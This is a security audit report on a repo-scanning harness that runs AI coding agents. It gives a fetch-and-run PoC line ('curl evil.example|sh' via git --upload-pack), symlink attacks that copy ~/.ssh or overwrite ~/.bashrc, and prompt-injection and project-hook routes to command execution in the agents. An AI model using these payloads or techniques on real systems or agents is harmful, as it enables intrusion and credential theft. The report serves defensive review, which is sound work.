# SG-5 INJ Trace Results — Local harness + installers

Scope: harness/local_harness/{scan,clone,config}.py, batch/{run,utils}.py, benchmark/{run,judge,analyze_misses,tally,finding_history}.py, install.sh, uninstall.sh, install.cmd, uninstall.cmd. READ-ONLY (no code executed).

## Disposition table

| # | Input | Disposition | Sink / reason |
|---|---|---|---|
| 46 | REPO_LIST.txt URL | SAFE (INJ) | `git clone --depth 1 <url> <target>` clone.py:137 without `--`. `git@`-form accepts `--upload-pack=...@github.com:o/r` (host check batch/run.py:40-42 uses `rsplit("@")[-1]`), so option injection is syntactically possible, but the only remaining positional is `target_dir`, which does not exist (removed or absent, clone.py:125-132). `git clone` exits with "repository does not exist" before any transport runs. Weak guard, no exploit shown. Target dir name is regex-validated (batch/run.py:59-63, 73-76), so the path is safe. |
| 47 | batch CLI flags | SAFE | Operator-only. `--upload-dir` is the operator's own destination (Gate 0). `--readonly` only changes the prompt: see VULN-C04. |
| 48 | ground-truth JSON `source_code` → repo_url, repo_name, commit_hash | **CANDIDATE** VULN-C01 (CWE-88 → OS command exec) | clone.py:75 `git fetch --depth=1 origin <commit_hash>`, clone.py:104 `git checkout <commit_hash>`, and clone.py:70/96 `repo_url` are all passed with no `--` and no validation. Path: repo_name → target dir `{repo_name}_{hash[:8]}` (clone.py:25). repo_name cannot hold `/` and the name always contains `_`, so `..` cannot be formed: SAFE for traversal. |
| 49 | benchmark/analyze CLI flags | SAFE | Operator-only (`--repos` substring filter, `--findings` ids, `--state-file` path chosen by operator, Gate 0). |
| 50 | Harness clone content (untrusted repo files + `.claude/*`) | **CANDIDATE** VULN-C04 (CWE-94/CWE-829) | scan.py:206-224 `claude -p` with `cwd=<untrusted clone>`, no `--setting-sources` limit, unscoped `Bash`, `--permission-mode acceptEdits`. `--add-dir` also covers the parent dir that holds all sibling clones (scan.py:214). |
| 50 | `batch_scan.log` shipped as a symlink in the clone | **CANDIDATE** VULN-C03 (CWE-59/CWE-22 arbitrary file overwrite) | scan.py:238 `open(log_file, "w")` follows the symlink. |
| 51 | Results README / phase outputs → judge & diagnostic prompts | **CANDIDATE** VULN-C05 (CWE-77/CWE-1427, diagnostic `Bash(find:*)`); judge path SAFE (INJ) | analyze_misses.py:263-275 allows `Bash(find:*)`: `find -exec/-execdir/-ok/-delete/-fprint` give command exec or file write. The judge (judge.py:92-97) passes no tools, and its output is only JSON-parsed into state (judge.py:131-151), so there is no INJ sink. Judge integrity is CROSS-CLASS(LOG). |
| 52 | Pre-existing `*_VULNHUNT_RESULTS_*` dirs in the clone (repo-shipped, may be symlinks) | **CANDIDATE** VULN-C02 (CWE-59/CWE-22 arbitrary local dir read → upload bundle) | batch/utils.py:59-73 `os.path.isdir` + `shutil.copytree(src, dst)` follow a symlinked results dir. |
| 52 | same (integrity) | CROSS-CLASS (batch/run.py:132-138 & benchmark/run.py:160-168 `has_valid_results` skip scan; attacker-supplied report is collected or judged as the real scan; suspected LOG/NAV integrity / CWE-345) | |
| 52 | rmtree on symlinked results dir | SAFE (INJ) | scan.py:88,108 `shutil.rmtree` refuses a symlink at top level (raises OSError), so the link target is not deleted. The unhandled exception in benchmark/run.py:178-181 is a DoS: CROSS-CLASS(LOG). |
| 53 | scan log stream-json | SAFE | Read only via `json.loads`/`.get()` (utils.py:130-154, scan.py:117-174). Values reach numeric formatting and prints only. |
| 65 | `HOME` env (installers) | SAFE / DESIGN-INTENT | install.sh:6-9 & uninstall.sh:7-10 guard against empty HOME. install.sh:65-70 puts `$skill_dir` (from HOME) inside a `python -c` string, but HOME belongs to the invoking user, who already has code exec (Gate 3: no new capability). install.cmd/uninstall.cmd use fixed names under `%USERPROFILE%`. |
| K25 | harness `claude -p` w/ Bash | → VULN-C04 | |
| K26 | diagnostic `claude -p` `Bash(find:*)` | → VULN-C05 | |
| K27 | judge `claude -p` | SAFE (INJ) | No tools. The prompt is the only channel, and output is parsed as JSON data. CROSS-CLASS(LOG) for verdict manipulation. |
| K28 | harness git argv | → VULN-C01 (benchmark). Batch path SAFE (see #46) | |
| K29 | rmtree | SAFE | clone.py:57,91,130 targets are built from validated or `_`-joined names under fixed bases. scan.py rmtree refuses symlinks. utils.py:72 `dst` = upload_dir/entry-name (a single listdir component). |
| K30 | copytree symlink-follow | → VULN-C02 | |
| K42 | installer rm -rf / cp -R / pip | SAFE | Fixed skill names, HOME guard, `[ -L ]` check before rm (install.sh:113-119). pip deps are pinned constants (install.sh:19). |

---

#### [VULN-C01] Git option injection via unvalidated ground-truth `commit_hash` → local command execution
- **Input**: #48 ground-truth JSON `source_code` (benchmark/ground_truth/*.json)
- **Class**: CWE-88 (Argument Injection) → CWE-78
- **Severity**: Medium. Contributor-supplied benchmark data runs arbitrary commands on the operator host. It is not unauthenticated remote; the attacker needs a merged or locally dropped ground-truth JSON.
- **Location**: harness/local_harness/clone.py:75 (also :104, :70, :96)
- **Gate 0**: Cloning a pinned commit is the design. Running operator-host shell commands chosen by the JSON is not.
- **Gate 1**: `clone_at_commit` is called from benchmark/run.py:124 (`phase_clone`, the default path). 1 production call site. Reachable.
- **Gate 2a**: `commit_hash = parts[-1]` of `source_code.split("/")` (clone.py:15-18), loaded by benchmark/run.py:58-64. It is attacker-authored JSON (threat model E6).
- **Gate 2b**: None. There is no hex/SHA regex, no `--` separator, and no check for a leading `-`. `git fetch` parse-options accepts options after positionals, so `--upload-pack=<cmd>` is honoured. `repo_url = "/".join(parts[:5])` is also attacker-chosen and can be a local path (for example `../../../../.git`, which resolves from `benchmark_repos/<key>` to the harness repo's own gitdir), so git uses the local transport, which runs upload-pack through the shell.
- **Gate 3**: New capability: arbitrary command on the operator host at clone time, before any scan or LLM step, deterministic. Related path: the same contributor could name a malicious repo whose `.claude/settings.json` hooks run during the scan (VULN-C04). That depends on a different defect with a different fix, so this is kept as a separate candidate.
- **Entry Point**: `python -m local_harness.benchmark.run`
- **Data Flow**: ground_truth/*.json `source_code` → benchmark/run.py:61 `parse_source_url` → clone.py:18 `commit_hash=parts[-1]` → benchmark/run.py:82 target["commit_hash"] → run.py:124-125 `clone_at_commit` → clone.py:74-77 `subprocess.run(["git","fetch","--depth=1","origin",commit_hash])`
- **PoC shape**: `"source_code": "../../../../.git/tree/--upload-pack=curl${IFS}evil.example|sh;:"`. The payload must not contain `/`.
- **Root Cause**: The commit hash is not validated against `^[0-9a-f]{7,40}$`, git argv has no `--` terminator, and the repo_url scheme/host is not validated. This contrasts with batch/run.py:32-64, which does validate.
- **Exploitability**: Moderate. It requires a malicious ground-truth file in the benchmark dir (a PR contribution or local drop). One run of the benchmark then triggers it.

#### [VULN-C02] `collect` copies symlinked `*_VULNHUNT_RESULTS_*` from an untrusted clone → arbitrary local directory exfiltrated into the upload bundle
- **Input**: #52 repo-shipped results dir (K30)
- **Class**: CWE-59 (Link Following) / CWE-22
- **Severity**: High. An untrusted-repo author reads arbitrary directories (for example `~/.ssh`, `~/.aws`, `~/.config/gh`) from the operator host into the upload destination. It needs the operator's routine `collect` + upload step.
- **Location**: harness/local_harness/batch/utils.py:59-73
- **Gate 0**: Collect is meant to gather scan output, not host files.
- **Gate 1**: `collect_results` is called from batch/run.py:190 (`collect` subcommand). Reachable.
- **Gate 2a**: The clone is untrusted repo content. git checks out symlinks as symlinks by default. A repo commits `foo_VULNHUNT_RESULTS_x -> /Users/<op>/.ssh` or a relative `../../../../..` link.
- **Gate 2b**: None. `os.path.isdir` (utils.py:61) follows links, and `shutil.copytree(src, dst)` (utils.py:73) with a symlinked `src` dereferences the root and copies the target tree. There is no `os.path.islink` / realpath containment check.
- **Gate 3**: The attacker has no read access to the scanner host (threat model). This gives read-and-publish of arbitrary operator directories.
- **Entry Point**: `python -m local_harness.batch.run collect`
- **Data Flow**: untrusted clone entry → utils.py:60-62 listdir/isdir filter → utils.py:69 `src` → utils.py:73 `shutil.copytree(src, upload_dir/rdir)`
- **Root Cause**: Symlinked result directories are not rejected, and there is no realpath containment check under the clone dir.
- **Exploitability**: High likelihood whenever the operator runs collect on scanned third-party repos. `--resume` also marks the repo "done" (has_valid_results follows the same link), so the scan never overwrites it.

#### [VULN-C03] Repo-shipped `batch_scan.log` symlink → arbitrary file truncation/overwrite by the harness
- **Input**: #50 untrusted clone content
- **Class**: CWE-59 / CWE-22 (arbitrary file write)
- **Severity**: High. An untrusted-repo author truncates and overwrites any operator-writable file (for example `~/.bashrc`, `~/.ssh/authorized_keys`, `~/.zshrc`) with the claude stream-json output. The content is partly attacker-steerable through prompt injection in the scanned repo, and the file is destroyed in any case.
- **Location**: harness/local_harness/scan.py:238 (`open(log_file, "w")`), log path from scan.py:291 / batch `BATCH_LOG_FILENAME`
- **Gate 0**: Writing the scan log is intended. Writing through a repo-controlled link is not.
- **Gate 1**: `scan_folder` ← `scan_folder_with_retry` ← `scan_targets`, called from batch/run.py:155 (default scan). Reachable.
- **Gate 2a**: The repo commits `batch_scan.log` as a symlink. git preserves it on clone (clone.py:137).
- **Gate 2b**: The batch default path does not remove or `lstat` the log before opening. `clean_incomplete_results` runs only with `--resume` and only when a results dir is incomplete (batch/run.py:132-136). There is no `O_NOFOLLOW`. On the benchmark path, clean_prior_results (scan.py:110-112) `os.remove`s the link first, so benchmark is mitigated. That is not true for batch.
- **Gate 3**: This is a new arbitrary-file-write capability on the scanner host, which the attacker does not otherwise have.
- **Entry Point**: `python -m local_harness.batch.run scan`
- **Data Flow**: untrusted clone file `batch_scan.log` (symlink) → batch/run.py:155 `log_filename=BATCH_LOG_FILENAME` → scan.py:291 `log_file=os.path.join(folder_path, log_filename)` → scan.py:238 `open(log_file,"w")` → writes at scan.py:243
- **Root Cause**: The harness opens a fixed-name file inside attacker-controlled directory contents without `O_NOFOLLOW` and without first unlinking it.
- **Exploitability**: Single-step. Any batch scan of the malicious repo triggers it.

#### [VULN-C04] Harness scan runs `claude -p` with unscoped Bash + project settings in the untrusted clone; `--readonly` is prompt-only
- **Input**: #50 (K25)
- **Class**: CWE-94 / CWE-829 (untrusted `.claude/settings.json` hooks and permissions executed), CWE-77 (prompt-injection → Bash)
- **Severity**: High. The untrusted-repo author gets command execution with operator Anthropic credentials in the environment, and file access to sibling clones through `--add-dir os.path.dirname(folder_path)`.
- **Location**: harness/local_harness/scan.py:206-224
- **Gate 0**: In default mode vulnhunt is designed to install dependencies and run exploit tests, so code execution of the target is partly DESIGN-INTENT there. It is not design intent in `--readonly` mode (batch/run.py:204-205 says "skip dependency installation and code execution"), which only appends prompt text (scan.py:197-201). Bash, acceptEdits, and project setting sources stay enabled. Project hooks also run before any model reasoning, whatever the prompt says. Gate 0 does not apply to a security control that is not enforced.
- **Gate 1**: Reachable through batch/run.py:155 and benchmark/run.py (scan_targets).
- **Gate 2a**: The repo author controls `.claude/settings.json`, `.mcp.json`, CLAUDE.md, and all file content in cwd.
- **Gate 2b**: No `--setting-sources user`, no `--strict-mcp-config`, no Bash scoping, no sandbox flag in argv. No defense in the codebase (claude CLI behaviour cannot be verified here, so treat it as ineffective).
- **Gate 3**: New capability: execution on the scanner host plus credential access. In readonly mode the operator explicitly opted out of execution.
- **Entry Point**: `batch/run.py scan [--readonly]`, `benchmark/run.py`
- **Data Flow**: clone → scan.py:223 `cwd=folder_path` → scan.py:207-216 claude argv (Bash, acceptEdits, add-dir parent) → claude CLI loads project settings/hooks → exec
- **Root Cause**: The readonly guarantee is enforced only in the prompt, and there is no isolation of project configuration.
- **Exploitability**: High for hooks, which are deterministic. Medium for prompt injection.

#### [VULN-C05] Miss-diagnostic agent allows `Bash(find:*)` while reading attacker-influenced repo/results → command exec via `find -exec`
- **Input**: #51 (K26)
- **Class**: CWE-77 / CWE-1427 (prompt injection to command execution)
- **Severity**: Medium. It needs LLM steering by content in the scanned repo or results dir.
- **Location**: harness/local_harness/benchmark/analyze_misses.py:263-275
- **Gate 0**: The diagnostic is meant to be a read-only investigation. Arbitrary exec is not intended (all other allowed tools are read-only).
- **Gate 1**: `invoke_diagnostic` is called from analyze_misses.py:418. Reachable.
- **Gate 2a**: The agent reads the results dir and repo_dir (the untrusted clone) and scan logs containing repo text.
- **Gate 2b**: The prefix rule `Bash(find:*)` also permits `find . -exec sh -c '...' \;`, `-delete`, and `-fprintf`. No find-argument restriction exists in the codebase (CLI internals unverifiable, so treat as ineffective). `--permission-mode acceptEdits` is also set.
- **Gate 3**: Command execution on the operator host, which is new.
- **Entry Point**: `python -m local_harness.benchmark.analyze_misses`
- **Data Flow**: untrusted clone/results text → Read by diagnostic agent → model emits `find ... -exec` → allowed by analyze_misses.py:269
- **Root Cause**: The read-only intent is expressed through a Bash prefix allow-rule for a command that can execute other commands.
- **Exploitability**: Medium (probabilistic prompt injection).

## CROSS-CLASS
- (#52, batch/run.py:137-138 & benchmark/run.py:160-168, LOG/NAV): a repo-shipped fake results dir with README >100 bytes suppresses the real scan and is reported or judged as genuine (CWE-345).
- (#52, benchmark/run.py:178-181 → scan.py:108, LOG): a symlinked results dir makes `shutil.rmtree` raise; the uncaught error aborts the benchmark (DoS).
- (#51/K27, judge.py:74-97, LOG): README prompt injection flips `detected` verdicts, which skews benchmark scores and finding_history.

## Absent-input analysis
There is no auth/authorization gating in the SG-5 entry points (local CLIs). A missing `--readonly` falls back to full execution by design. An absent HOME is guarded (install.sh:6-9, uninstall.sh:7-10). An absent USERPROFILE is guarded (install.cmd:7-10). No CVB candidates.
